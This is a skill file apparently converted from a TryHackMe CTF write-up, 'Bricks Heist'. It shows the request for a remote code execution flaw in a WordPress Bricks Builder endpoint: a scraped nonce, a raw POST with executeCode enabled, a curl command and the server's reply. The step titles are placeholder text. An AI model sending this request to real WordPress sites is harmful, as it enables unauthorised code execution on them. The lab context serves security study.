---
id: challenge-tryhack3m-bricks-heist-8e013a
name: TryHack3M: Bricks Heist
description: Public tryhackme write-up for TryHack3M: Bricks Heist.
category: misc
triggers: [tryhack3m bricks heist, encoding, tryhackme, tryhack3m, bricks, heist]
tools: [burpsuite, curl, netcat, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-167ae7ba81d9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# TryHack3M: Bricks Heist

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-167ae7ba81d9.json` (`TECH-13DC7A1B14629088`)
**Source validation:** `imported`

## When to use

- TryHack3M: Bricks Heist
- encoding
- TryHackMe

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: var bricksData = ...,"nonce":"2ce88d6cd2",... ****

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** `POST /wp-json/bricks/v1/render_element HTTP/2 Host: bricks.thm Accept-Language: en-GB,en-US;q=0.9,en;q=0.8 Content-Type: application/json Content-Length: 154 {"postId": 1,"nonce": "2ce88d6cd2","element": {"name": "code","settings": {"executeCode": "true","code": ""}}}

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl --path-as-is -i -s -k -X $'POST' \
    -H $'Host: bricks.thm' -H $'Accept-Language: en-GB,en-US;q=0.9,en;q=0.8' -H $'Content-Type: application/json' -H $'Content-Length: 154' \
    --data-binary $'{\"postId\": 1,\"nonce\": \"2ce88d6cd2\",\"element\": {\"name\": \"code\",\"settings\": {\"executeCode\": \"true\",\"code\": \"\"}}}' \
    $'https://bricks.thm/wp-json/bricks/v1/render_element'
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** HTTP/2 200 OK X-Robots-Tag: noindex Link: ; rel="https://api.w.org/" X-Content-Type-Options: nosniff Access-Control-Expose-Headers: X-WP-Total, X-WP-TotalPages, Link Access-Control-Allow-Headers: Authorization, X-WP-Nonce, Content-Disposition, Content-MD5, Content-Type Allow: POST Content-Length: 56 Content-Type: application/json; charset=UTF-8 Date: Sun, 05 May 2024 08:45:42 GMT Server: Apache {"data":{"html":"Exception: \/data\/www\/default\nEND"}}

## Placeholders to review

`POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
